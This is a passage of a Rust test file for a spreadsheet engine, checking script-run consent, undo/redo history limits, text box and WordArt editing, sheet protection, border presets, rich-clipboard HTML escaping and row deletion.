    let (id, params) = s.journal.iter().find(|(id, _)| id == "automate.runScript").cloned().expect("the run is journaled");
    assert!(params.get("trusted").is_none(), "{params}");
    let mut fresh = opened_with_script();
    assert!(fresh.execute(&id, params.clone()).is_err());
    assert_eq!(v(&fresh, "B1"), Value::Empty);
    // The person's own consent for the call is still theirs to give.
    let mut consent = params;
    consent["trusted"] = json!(true);
    fresh.execute(&id, consent).unwrap();
    assert_eq!(v(&fresh, "B1"), Value::Text("ran".into()));
}

#[test]
fn run_script_commands_must_be_an_array_and_an_empty_one_leaves_the_name_to_run() {
    let mut s = sales();
    s.execute("automate.newScript", json!({"name": "S", "commands": [{"command": "cell.set", "params": {"cell": "N1", "input": "x"}}]})).unwrap();
    assert!(s.execute("automate.runScript", json!({"name": "S", "commands": "junk"})).is_err());
    assert_eq!(v(&s, "N1"), Value::Empty);
    assert_eq!(s.execute("automate.runScript", json!({"name": "S", "commands": []})).unwrap()["ran"], 1);
    assert_eq!(v(&s, "N1"), Value::Text("x".into()));
}

#[test]
fn redo_selects_the_redone_cell() {
    // #1855: type into A1..A3, click A1, undo, redo: the selection follows the edit to A3.
    let mut s = s();
    for (cell, text) in [("A1", "first"), ("A2", "second"), ("A3", "third")] {
        s.execute("selection.set", json!({"cell": cell})).unwrap();
        s.execute("cell.set", json!({"cell": cell, "input": text})).unwrap();
    }
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().selection.a1(), "A3");
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(v(&s, "A3"), Value::from("third"));
    assert_eq!(s.doc().unwrap().selection.a1(), "A3");
}

#[test]
fn bulk_formula_history_is_bounded_and_latest_edit_still_undoes() {
    use std::sync::Arc;

    use gridcraft_model::{Cell, Formula, Workbook};

    let mut current = Arc::new(Workbook::new());
    let mut history = Vec::new();
    let budget = 64 * 1024;
    for version in 0..5 {
        let previous = current.clone();
        let mut next = (*previous).clone();
        let sheet = next.sheet_mut(0).unwrap();
        for row in 0..128 {
            sheet.cells.set(CellRef::new(row, 0), Cell::formula(Formula::new(&format!("=B{}+{}", row + 1, version))));
        }
        current = Arc::new(next);
        crate::push_history_with_budget(&mut history, format!("edit {version}"), previous, &current, crate::Selection::default(), budget);
    }
    assert!(history.len() < 5, "bulk edits should evict old steps before reaching the count limit");
    assert_eq!(history.last().unwrap().label, "edit 4");
    assert!(history.len() == 1 || history.iter().map(|e| e.retained_bytes).sum::<usize>() <= budget);

    let mut session = s();
    let doc = session.doc_mut().unwrap();
    doc.wb = current;
    doc.undo = history;
    session.execute("edit.undo", json!({})).unwrap();
    assert_eq!(session.doc().unwrap().wb.active().unwrap().cells.get(CellRef::new(0, 0)).unwrap().formula.as_ref().unwrap().text, "B1+3");
    session.execute("edit.redo", json!({})).unwrap();
    assert_eq!(session.doc().unwrap().wb.active().unwrap().cells.get(CellRef::new(0, 0)).unwrap().formula.as_ref().unwrap().text, "B1+4");
}

#[test]
fn undoing_bulk_edits_keeps_every_step_to_redo() {
    // #3865 (fuzz seed 91): the bulk of a whole-column border lives in the current workbook while
    // the step is on the undo stack, but in the snapshots once it is undone. Undoing must not
    // drop redo steps for that: redoing them all gives back the workbook as it was.
    let mut s = s();
    for col in ["A:A", "C:C"] {
        s.execute("home.borders", json!({"preset": "outside", "range": col})).unwrap();
        s.execute("cell.set", json!({"cell": "B1", "input": col})).unwrap();
    }
    let end = s.doc().unwrap().wb.clone();
    let n = s.doc().unwrap().undo.len();
    assert_eq!(n, 4);
    s.execute("edit.undo", json!({"steps": n})).unwrap();
    assert_eq!(s.doc().unwrap().redo.len(), n);
    s.execute("edit.redo", json!({"steps": n})).unwrap();
    assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &end));
    assert_eq!(v(&s, "B1"), Value::from("C:C"));
}

#[test]
fn small_edits_keep_the_full_undo_depth() {
    let mut session = s();
    for number in 0..100 {
        session.execute("cell.set", json!({"cell": "A1", "input": number.to_string()})).unwrap();
    }
    assert_eq!(session.doc().unwrap().undo.len(), 100);
    session.execute("edit.undo", json!({"steps": 100})).unwrap();
    assert_eq!(v(&session, "A1"), Value::Empty);
}

#[test]
fn shape_text_edit_undo_redo_and_noop() {
    let mut s = s();
    let id = s.execute("insert.textBox", json!({"at": "C4", "width": 210, "height": 90, "text": "Original"})).unwrap()["shape"].clone();
    let original = s.doc().unwrap().wb.active().unwrap().shapes[0].clone();
    let mut changed = original.clone();
    changed.text = "First line\n\nSecond line & <text>".into();
    let undo_len = s.doc().unwrap().undo.len();
    s.execute("shape.setText", json!({"id": id, "text": changed.text})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0], changed);
    assert_eq!(s.doc().unwrap().undo.len(), undo_len + 1);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0], original);

    let before_noop = s.doc().unwrap().wb.clone();
    let revision = s.doc().unwrap().revision;
    s.execute("shape.setText", json!({"id": id, "text": "Original"})).unwrap();
    assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before_noop));
    assert_eq!(s.doc().unwrap().revision, revision);
    assert_eq!(s.doc().unwrap().undo.len(), undo_len);
    assert_eq!(s.doc().unwrap().redo.len(), 1);
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0], changed);

    s.execute("shape.setText", json!({"id": id, "text": ""})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].text, "");
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0], changed);
}

#[test]
fn shape_outline_makes_an_imported_no_line_shape_visible() {
    let mut s = s();
    let id = s.execute("insert.textBox", json!({"at": "C4", "width": 210, "height": 90, "text": "Box"})).unwrap()["shape"].clone();
    s.execute("shape.setText", json!({"id": id, "text": "Box"})).unwrap();
    let si = s.doc().unwrap().wb.active_sheet();
    crate::cmd::edit(&mut s, |cx| {
        cx.sheet_mut(si)?.shapes[0].format.no_line = true;
        Ok(serde_json::Value::Null)
    })
    .unwrap();
    s.execute("chart.shapeOutline", json!({"kind": "shape", "id": id, "color": "#FF0000"})).unwrap();
    let shape = s.doc().unwrap().wb.active().unwrap().shapes[0].clone();
    assert!(!shape.format.no_line);
    assert_eq!(shape.line, gridcraft_model::Color::from_hex("#FF0000").unwrap());
}

#[test]
fn shape_text_rejects_invalid_targets_and_params() {
    let mut s = s();
    let id = s.execute("insert.textBox", json!({"text": "Original"})).unwrap()["shape"].clone();
    let rectangle = s.execute("insert.shape", json!({"kind": "rectangle", "text": "Rectangle"})).unwrap()["shape"].clone();
    let before = s.doc().unwrap().wb.clone();
    let undo_len = s.doc().unwrap().undo.len();
    for params in [
        json!({}),
        json!({"id": id}),
        json!({"id": id, "text": 12}),
        json!({"id": "1", "text": "bad id"}),
        json!({"id": -1, "text": "bad id"}),
        json!({"id": 1.5, "text": "bad id"}),
        json!({"id": u64::from(u32::MAX) + 1, "text": "bad id"}),
        json!({"id": 999, "text": "unknown"}),
        json!({"id": rectangle, "text": "not a text box"}),
    ] {
        assert!(matches!(s.execute("shape.setText", params), Err(crate::EngineError::BadParams { .. })));
        assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before));
        assert_eq!(s.doc().unwrap().undo.len(), undo_len);
    }
    s.execute("home.insertSheet", json!({})).unwrap();
    assert!(matches!(s.execute("shape.setText", json!({"id": id, "text": "wrong sheet"})), Err(crate::EngineError::BadParams { .. })));
    assert_eq!(s.doc().unwrap().wb.sheet(0).unwrap().shapes[0].text, "Original");
    assert!(s.doc().unwrap().wb.active().unwrap().shapes.is_empty());
}

#[test]
fn shape_text_respects_sheet_protection() {
    let mut s = s();
    let id = s.execute("insert.textBox", json!({"text": "Original"})).unwrap()["shape"].clone();
    s.execute("review.protectSheet", json!({})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    let undo_len = s.doc().unwrap().undo.len();
    assert!(s.execute("shape.setText", json!({"id": id, "text": "Changed"})).is_err());
    assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before));
    assert_eq!(s.doc().unwrap().undo.len(), undo_len);
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("shape.setText", json!({"id": id, "text": "Changed"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].text, "Changed");
}

#[test]
fn shape_text_is_capped_like_a_cell() {
    let mut s = s();
    let id = s.execute("insert.textBox", json!({"text": "Original"})).unwrap()["shape"].clone();
    // The cap counts characters, not bytes.
    let longest = "é".repeat(32_767);
    s.execute("shape.setText", json!({"id": id, "text": longest})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].text.chars().count(), 32_767);
    let undo_len = s.doc().unwrap().undo.len();
    let too_long = "x".repeat(32_768);
    assert!(matches!(s.execute("shape.setText", json!({"id": id, "text": too_long})), Err(crate::EngineError::BadParams { .. })));
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].text.chars().count(), 32_767);
    assert_eq!(s.doc().unwrap().undo.len(), undo_len);
}

#[test]
fn shape_text_edit_survives_xlsx_roundtrip() {
    let mut s = s();
    s.execute("insert.textBox", json!({"text": "Imported"})).unwrap();
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    s.execute("file.open", json!({"name": "text-box.xlsx", "base64": saved["base64"]})).unwrap();
    let id = s.doc().unwrap().wb.active().unwrap().shapes[0].id;
    let text = "Edited & <escaped>\n\nLast line\n";
    s.execute("shape.setText", json!({"id": id, "text": text})).unwrap();
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    s.execute("file.open", json!({"name": "edited.xlsx", "base64": saved["base64"]})).unwrap();
    let shape = &s.doc().unwrap().wb.active().unwrap().shapes[0];
    assert_eq!(shape.kind, gridcraft_model::ShapeKind::TextBox);
    assert_eq!(shape.text, text);
}

#[test]
fn word_art_insert_respects_sheet_protection() {
    let mut s = s();
    s.execute("review.protectSheet", json!({})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    let undo_len = s.doc().unwrap().undo.len();
    assert!(s.execute("insert.wordArt", json!({})).is_err());
    assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before));
    assert_eq!(s.doc().unwrap().undo.len(), undo_len);
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("insert.wordArt", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes.len(), 1);
}

#[test]
fn word_art_inserts_with_defaults_and_undoes() {
    use gridcraft_model::ShapeKind;
    let mut s = s();
    // Empty params: default style and text, no dialog.
    let r = s.execute("insert.wordArt", json!({})).unwrap();
    assert!(s.take_ui_requests().is_empty());
    let shape = s.doc().unwrap().wb.active().unwrap().shapes[0].clone();
    assert_eq!(shape.id, r["shape"].as_u64().unwrap() as u32);
    assert_eq!(shape.kind, ShapeKind::WordArt);
    assert_eq!(shape.text, crate::cmd::wordart::DEFAULT_TEXT);
    assert!(shape.anchor.width > 8.0 && shape.format.text_color.is_some());
    // Named style plus overrides; restyle and edit the text through wordArt.set.
    s.execute("insert.wordArt", json!({"style": "ember", "text": "Q3", "fontSize": 60, "shadow": false, "outline": "#112233", "outlineWidth": 3}))
        .unwrap();
    let ember = s.doc().unwrap().wb.active().unwrap().shapes[1].clone();
    assert_eq!(ember.format.font_size, Some(60.0));
    assert_eq!((ember.format.text_shadow, ember.format.text_outline.map(|o| o.1)), (None, Some(3.0)));
    s.execute("wordArt.set", json!({"id": ember.id, "style": 3, "text": "Q4"})).unwrap();
    let styled = s.doc().unwrap().wb.active().unwrap().shapes[1].clone();
    assert_eq!((styled.text.as_str(), styled.format.italic), ("Q4", true));
    s.execute("shape.setText", json!({"id": ember.id, "text": "Q5"})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[1], ember);
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[1].text, "Q4");
    // Moves and deletes like any floating shape.
    s.execute("object.move", json!({"kind": "shape", "id": ember.id, "at": "D4"})).unwrap();
    s.execute("object.delete", json!({"kind": "shape", "id": ember.id})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes.len(), 1);
}

#[test]
fn word_art_rejects_hostile_params() {
    let mut s = s();
    let id = s.execute("insert.wordArt", json!({})).unwrap()["shape"].clone();
    let rectangle = s.execute("insert.shape", json!({"kind": "rectangle"})).unwrap()["shape"].clone();
    let before = s.doc().unwrap().wb.clone();
    for (cmd, params) in [
        ("insert.wordArt", json!({"style": "No Such Style"})),
        ("insert.wordArt", json!({"style": 99})),
        ("insert.wordArt", json!({"style": -1})),
        ("insert.wordArt", json!({"text": 5})),
        ("insert.wordArt", json!({"text": ""})),
        ("insert.wordArt", json!({"text": "x".repeat(crate::cmd::wordart::MAX_CHARS + 1)})),
        ("insert.wordArt", json!({"fill": "not a colour"})),
        ("wordArt.set", json!({})),
        ("wordArt.set", json!({"id": 999})),
        ("wordArt.set", json!({"id": rectangle})),
        ("shape.setText", json!({"id": id, "text": ""})),
    ] {
        assert!(matches!(s.execute(cmd, params), Err(crate::EngineError::BadParams { .. })), "{cmd}");
        assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before));
    }
    // Absurd sizes are clamped, not trusted.
    s.execute("insert.wordArt", json!({"fontSize": 1e12, "width": 1e300, "height": -5})).unwrap();
    let big = &s.doc().unwrap().wb.active().unwrap().shapes[2];
    assert!(big.anchor.width <= 4000.0 && big.anchor.height >= 8.0 && big.format.font_size == Some(400.0));
}

#[test]
fn word_art_survives_xlsx_roundtrip() {
    use gridcraft_model::ShapeKind;
    let mut s = s();
    s.execute("insert.wordArt", json!({"style": "Lagoon", "text": "Sales <2026>\nOutlook & more"})).unwrap();
    let before = s.doc().unwrap().wb.active().unwrap().shapes[0].clone();
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    s.execute("file.open", json!({"name": "wordart.xlsx", "base64": saved["base64"]})).unwrap();
    let after = &s.doc().unwrap().wb.active().unwrap().shapes[0];
    assert_eq!(after.kind, ShapeKind::WordArt);
    assert_eq!(after.text, before.text);
    assert_eq!(after.format.text_color, before.format.text_color);
    assert_eq!(after.format.text_outline, before.format.text_outline);
    assert_eq!(after.format.text_shadow, before.format.text_shadow);
    assert_eq!((after.format.bold, after.format.italic, after.format.font_size), (true, true, before.format.font_size));
    assert!(after.format.no_line);
}

/// White text with a green outline (Mint Outline) prints its outline, so it is not invisible on a
/// white page.
#[test]
fn word_art_outline_prints() {
    let mut s = s();
    s.execute("insert.wordArt", json!({"style": "Mint Outline", "text": "VISIBLE", "at": "A1"})).unwrap();
    let pdf = s.execute("file.exportPdf", json!({"range": "A1:G10"})).unwrap();
    let data = crate::io::base64_decode(pdf["base64"].as_str().unwrap()).unwrap();
    let text = String::from_utf8_lossy(&data);
    let outline = text.matches("0.18 0.608 0.416 rg").count();
    assert!(outline >= 1, "the outline colour (2E9B6A) is drawn");
    assert_eq!(text.matches("(VISIBLE) Tj").count(), 9, "eight outline copies under the white text");
    assert!(text.contains("1 1 1 rg"), "the white fill is drawn on top");
    // The last copy drawn is the filled text, in white; every outline copy comes before it.
    let before_fill = &text[..text.rfind("(VISIBLE) Tj").unwrap()];
    assert!(before_fill.rfind("1 1 1 rg") > before_fill.rfind("0.18 0.608 0.416 rg"), "the white fill is drawn last");
    assert_eq!(before_fill.matches("(VISIBLE) Tj").count(), 8);
}

#[test]
fn no_border_clears_only_shared_edges_and_undo_restores_them() {
    use gridcraft_core::RangeRef;
    use gridcraft_model::{BorderLine, Borders};

    for (range, neighbors) in [
        ("B2", &[("B1", "bottom"), ("B3", "top"), ("A2", "right"), ("C2", "left")][..]),
        (
            "B2:C3",
            &[("B1", "bottom"), ("C1", "bottom"), ("B4", "top"), ("C4", "top"), ("A2", "right"), ("A3", "right"), ("D2", "left"), ("D3", "left")][..],
        ),
    ] {
        let mut s = s();
        s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2, 3, 4], [5, 6, 7, 8], [9, 10, 11, 12], [13, 14, 15, 16]]})).unwrap();
        s.execute("cell.set", json!({"cell": "D4", "input": "=SUM(A1:C1)"})).unwrap();
        s.execute("home.bold", json!({"range": "A1:D4", "on": true})).unwrap();
        for preset in ["all", "diagonalDown"] {
            s.execute("home.borders", json!({"range": "A1:D4", "preset": preset, "style": "double", "color": "#CC3344"})).unwrap();
        }
        let before: Vec<_> = RangeRef::parse("A1:D4").unwrap().iter().map(|c| s.execute("cell.get", json!({"cell": c.a1()})).unwrap()).collect();
        s.execute("home.borders", json!({"range": range, "preset": "none"})).unwrap();
        let selected = RangeRef::parse(range).unwrap();
        for original in &before {
            let address = original["cell"].as_str().unwrap();
            let mut expected = original.clone();
            if selected.contains(CellRef::parse(address).unwrap()) {
                expected["style"]["borders"] = json!(Borders::default());
            } else if let Some((_, edge)) = neighbors.iter().find(|(cell, _)| *cell == address) {
                expected["style"]["borders"][*edge] = json!(BorderLine::default());
            }
            assert_eq!(s.execute("cell.get", json!({"cell": address})).unwrap(), expected, "clearing {range}, cell {address}");
        }
        s.execute("edit.undo", json!({})).unwrap();
        for original in before {
            assert_eq!(s.execute("cell.get", json!({"cell": original["cell"]})).unwrap(), original);
        }
    }
}

#[test]
fn no_border_handles_sheet_corners_without_creating_out_of_bounds_cells() {
    for (range, corner, neighbors) in [
        ("A1:B2", "A1", [("B1", "left"), ("A2", "top")]),
        ("XFC1048575:XFD1048576", "XFD1048576", [("XFC1048576", "right"), ("XFD1048575", "bottom")]),
    ] {
        let mut s = s();
        s.execute("home.borders", json!({"range": range, "preset": "all"})).unwrap();
        s.execute("home.borders", json!({"range": corner, "preset": "none"})).unwrap();
        for (neighbor, edge) in neighbors {
            assert_eq!(s.execute("cell.get", json!({"cell": neighbor})).unwrap()["style"]["borders"][edge]["style"], "None");
        }
        let sh = s.doc().unwrap().wb.active().unwrap();
        assert!(sh.cells.iter().all(|(c, _)| c.is_valid()));
        assert!(sh.cells.iter().count() <= 4);
    }
}

/// A preset in the allow-list must be listed in the command's catalog text and style the cells
/// (or clear them, for `none`); a name outside the list fails without touching the workbook.
#[test]
fn borders_accept_every_listed_preset_and_reject_the_rest() {
    use gridcraft_core::RangeRef;
    use gridcraft_model::Borders;

    let params = s().commands().into_iter().find(|c| c.id == "home.borders").unwrap().params;
    for preset in crate::cmd::format::BORDER_PRESETS {
        assert!(params.contains(preset), "{preset} missing from the catalog text");
        let mut s = s();
        if preset == "none" {
            s.execute("home.borders", json!({"range": "A1:C3", "preset": "all"})).unwrap();
        }
        s.execute("home.borders", json!({"range": "A1:C3", "preset": preset})).unwrap();
        let styled = RangeRef::parse("A1:C3")
            .unwrap()
            .iter()
            .any(|c| s.execute("cell.get", json!({"cell": c.a1()})).unwrap()["style"]["borders"] != json!(Borders::default()));
        assert_eq!(styled, preset != "none", "{preset}");
    }
    let mut s = s();
    let undo_count = s.doc().unwrap().undo.len();
    for bad in [json!("outsidee"), json!(""), json!(42), json!(true), json!(["all"])] {
        assert!(s.execute("home.borders", json!({"range": "A1", "preset": bad})).is_err(), "{bad}");
    }
    assert_eq!(s.doc().unwrap().undo.len(), undo_count);
    assert!(s.doc().unwrap().wb.active().unwrap().cells.iter().next().is_none());
}

#[test]
fn borders_treat_a_missing_or_null_preset_as_bottom() {
    for params in [json!({"range": "A1"}), json!({"range": "A1", "preset": null})] {
        let mut s = s();
        s.execute("home.borders", params).unwrap();
        let borders = &s.execute("cell.get", json!({"cell": "A1"})).unwrap()["style"]["borders"];
        assert_ne!(borders["bottom"]["style"], "None");
        assert_eq!(borders["top"]["style"], "None");
    }
}

#[test]
fn borders_respect_sheet_formatting_protection() {
    let mut s = s();
    s.execute("home.borders", json!({"range": "A1:B2", "preset": "all"})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    let undo_count = s.doc().unwrap().undo.len();
    for preset in ["none", "left"] {
        assert!(s.execute("home.borders", json!({"range": "A1", "preset": preset})).is_err());
        assert_eq!(s.doc().unwrap().wb.styles, before.styles);
        assert_eq!(s.doc().unwrap().wb.active().unwrap().cells, before.active().unwrap().cells);
        assert_eq!(s.doc().unwrap().undo.len(), undo_count);
    }
    s.execute("review.protectSheet", json!({"formatCells": true})).unwrap();
    s.execute("home.borders", json!({"range": "A1", "preset": "none"})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "B1"})).unwrap()["style"]["borders"]["left"]["style"], "None");
}

#[test]
fn copy_paste_shifts_formulas() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2], [3, 4]]})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "=A1+B1"})).unwrap();
    s.execute("edit.copy", json!({"range": "C1"})).unwrap();
    s.execute("selection.set", json!({"range": "C2"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(v(&s, "C2"), Value::Number(7.0));
    s.execute("edit.cut", json!({"range": "A1"})).unwrap();
    s.execute("selection.set", json!({"range": "E5"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(v(&s, "E5"), Value::Number(1.0));
    let f = s.execute("cell.get", json!({"cell": "C1"})).unwrap();
    assert_eq!(f["formula"], "=E5+B1");
}

#[test]
fn rich_clipboard_copies_selected_displayed_cells_and_styles() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "outside selection"})).unwrap();
    s.execute("range.setValues", json!({"range": "B2", "values": [[0.125, "<tag>&\"\nnext"], [0.25, "last"]]})).unwrap();
    s.execute("home.numberFormat", json!({"range": "B2:B3", "code": "0.0%"})).unwrap();
    s.execute("home.bold", json!({"range": "B2", "on": true})).unwrap();
    s.execute("home.italic", json!({"range": "B2", "on": true})).unwrap();
    s.execute("home.fontColor", json!({"range": "B2", "color": "#123456"})).unwrap();
    s.execute("home.fillColor", json!({"range": "B2", "color": "#FEDCBA"})).unwrap();
    let copied = s.execute("edit.copy", json!({"range": "B2:C3", "html": true})).unwrap();
    let html = copied["html"].as_str().expect("copy publishes HTML as well as plain text");
    assert_eq!(copied["text"], "12.5%\t\"<tag>&\"\"\nnext\"\n25.0%\tlast\n");
    assert!(html.starts_with("<table "));
    assert!(html.ends_with("</table>"));
    assert_eq!(html.matches("<tr>").count(), 2);
    assert_eq!(html.matches("<td ").count(), 4);
    assert!(html.contains("&lt;tag&gt;&amp;&quot;<br>next"));
    for content in ["12.5%", "25.0%", "font-weight:bold;", "font-style:italic;", "color:#123456;", "background:#FEDCBA;", "text-align:right;"] {
        assert!(html.contains(content), "missing {content}");
    }
    assert!(!html.contains("outside selection"));
    assert!(!html.contains("<html"));

    let cut = s.execute("edit.cut", json!({"range": "B2:C3", "html": true})).unwrap();
    assert_eq!(cut["html"], copied["html"]);
    assert_eq!(cut["text"], copied["text"]);
    s.execute("edit.paste", json!({"at": "E5", "text": cut["text"]})).unwrap();
    assert_eq!(v(&s, "E5"), Value::Number(0.125));
    assert_eq!(v(&s, "B2"), Value::Empty);
}

#[test]
fn copy_and_cut_return_html_only_when_requested() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
    for cmd in ["edit.copy", "edit.cut"] {
        for params in [json!({"range": "A1"}), json!({"range": "A1", "html": false})] {
            let r = s.execute(cmd, params).unwrap();
            assert_eq!(r["text"], "x\n");
            assert!(r.get("html").is_none(), "{cmd} must not bloat programmatic responses with HTML");
        }
        let r = s.execute(cmd, json!({"range": "A1", "html": true})).unwrap();
        assert!(r["html"].as_str().is_some_and(|h| h.contains(">x</td>")));
    }
}

#[test]
fn rich_clipboard_clips_merges_and_skips_hidden_rows() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "B2", "input": "merged"})).unwrap();
    s.execute("home.mergeCenter", json!({"range": "B2:D5"})).unwrap();
    s.execute("home.hideRows", json!({"rows": "3:3"})).unwrap();
    s.execute("cell.set", json!({"cell": "E4", "input": "side"})).unwrap();
    let copied = s.execute("edit.copy", json!({"range": "B2:C4", "html": true})).unwrap();
    let html = copied["html"].as_str().expect("merged copy publishes HTML");
    assert_eq!(copied["text"], "merged\t\n\t\n");
    assert_eq!(html.matches("<tr>").count(), 2);
    assert_eq!(html.matches("<td ").count(), 1);
    assert!(html.contains("rowspan=\"2\" colspan=\"2\""));
    assert!(html.contains(">merged</td>"));

    // A selection beginning inside a merge must keep its shape without copying
    // the original anchor's value from outside the selected rectangle.
    let copied = s.execute("edit.copy", json!({"range": "C3:E5", "html": true})).unwrap();
    let html = copied["html"].as_str().expect("partially selected merge publishes HTML");
    assert_eq!(html.matches("<tr>").count(), 2);
    assert_eq!(html.matches("<td ").count(), 3);
    assert!(html.contains("rowspan=\"2\" colspan=\"2\""));
    assert!(!html.contains("merged"));
    assert!(html.contains(">side</td>"));
}

#[test]
fn rich_clipboard_omits_html_for_large_ranges_without_truncating_text() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A10001", "input": "last cell"})).unwrap();
    let copied = s.execute("edit.copy", json!({"range": "A1:A10001", "html": true})).unwrap();
    assert!(copied.get("html").is_none(), "oversized HTML must be omitted, not partially copied");
    let text = copied["text"].as_str().unwrap();
    assert_eq!(text.lines().count(), 10_001);
    assert!(text.ends_with("last cell\n"));
    let copied = s.execute("edit.copy", json!({"range": "A10001", "html": true})).unwrap();
    assert!(copied["html"].as_str().is_some_and(|html| html.contains("last cell")));
}

#[test]
fn rich_clipboard_omits_html_when_escaping_exceeds_byte_budget() {
    let mut s = s();
    // Cells hold at most 32,767 characters, so 30 full cells of `&` (5 bytes each once escaped)
    // pass the 4 MiB HTML budget while the plain text stays far below it.
    let cell = "&".repeat(32_767);
    s.execute("range.setValues", json!({"range": "A1", "values": [vec![cell; 30]]})).unwrap();
    let copied = s.execute("edit.copy", json!({"range": "A1:AD1", "html": true})).unwrap();
    assert!(copied.get("html").is_none(), "an oversized escaped value must not produce partial HTML");
    assert_eq!(copied["text"].as_str().unwrap().len(), 30 * 32_767 + 30);
    assert!(copied["text"].as_str().unwrap().ends_with("&\n"));
}

#[test]
fn insert_delete_rows_adjust() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [3]]})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=SUM(A1:A3)"})).unwrap();
    s.execute("home.insertRows", json!({"rows": "2:2"})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "B1"})).unwrap()["formula"], "=SUM(A1:A4)");
    s.execute("cell.set", json!({"cell": "A2", "input": "10"})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Number(16.0));
    s.execute("home.deleteRows", json!({"rows": "1:1"})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Empty);
    assert_eq!(v(&s, "A1"), Value::Number(10.0));
}

#[test]
fn deleting_a_multi_area_row_selection_removes_every_area_and_undoes_once() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [3], [4], [5], [6]]})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=A6"})).unwrap();
    // Ctrl-select rows 2, 4 and 5:6 (A1 refs are 1-based).
    let sel = &mut s.doc_mut().unwrap().selection;
    sel.ranges = vec![gridcraft_core::RangeRef::rows(1, 1), gridcraft_core::RangeRef::rows(3, 3), gridcraft_core::RangeRef::rows(4, 5)];
    sel.active = CellRef::new(4, 0);
    s.doc_mut().unwrap().undo.clear();
    s.execute("home.deleteRows", json!({})).unwrap();
    assert_eq!((v(&s, "A1"), v(&s, "A2"), v(&s, "A3")), (Value::Number(1.0), Value::Number(3.0), Value::Empty));
    assert_eq!(s.execute("cell.get", json!({"cell": "B1"})).unwrap()["formula"], "=#REF!");
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!((1..=6).map(|r| v(&s, &format!("A{r}"))).collect::<Vec<_>>(), (1..=6).map(|n| Value::Number(n as f64)).collect::<Vec<_>>());
    assert!(s.doc().unwrap().undo.is_empty(), "one undo step restored all rows");
    // The explicit list form behaves the same, for columns too.
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2, 3, 4]]})).unwrap();
    s.execute("home.deleteColumns", json!({"cols": "A:A,C:C"})).unwrap();
    assert_eq!((v(&s, "A1"), v(&s, "B1"), v(&s, "C1")), (Value::Number(2.0), Value::Number(4.0), Value::Empty));
}

#[test]
#[allow(clippy::disallowed_methods)] // native-only test: timing the two deletes
fn deleting_many_separate_rows_takes_about_as_long_as_one_block() {
    // #2287: every 10th row of a 12,000-row sheet, as 1,200 single-row areas.
    let (rows, step) = (12_000u32, 10u32);
    let values: Vec<serde_json::Value> = (0..rows).map(|r| json!([r, r + 100_000, r + 200_000])).collect();
    let deleted = |r: u32| r >= 1 && (r - 1).is_multiple_of(step);
    let list = (0..rows).filter(|&r| deleted(r)).map(|r| format!("{0}:{0}", r + 1)).collect::<Vec<_>>().join(",");
    let build = || {
        let mut s = s();
        s.execute("range.setValues", json!({"range": "A1", "values": values})).unwrap();
        s.execute("cell.set", json!({"cell": "E1", "input": format!("=SUM(A1:A{rows})")})).unwrap();
        s.execute("cell.set", json!({"cell": "E3", "input": "=B25"})).unwrap();
        s
    };
    let mut block = build();
    let t = std::time::Instant::now();
    block.execute("home.deleteRows", json!({"rows": format!("2:{}", rows / step + 1)})).unwrap();
    let block_time = t.elapsed();

    let mut s = build();
    let t = std::time::Instant::now();
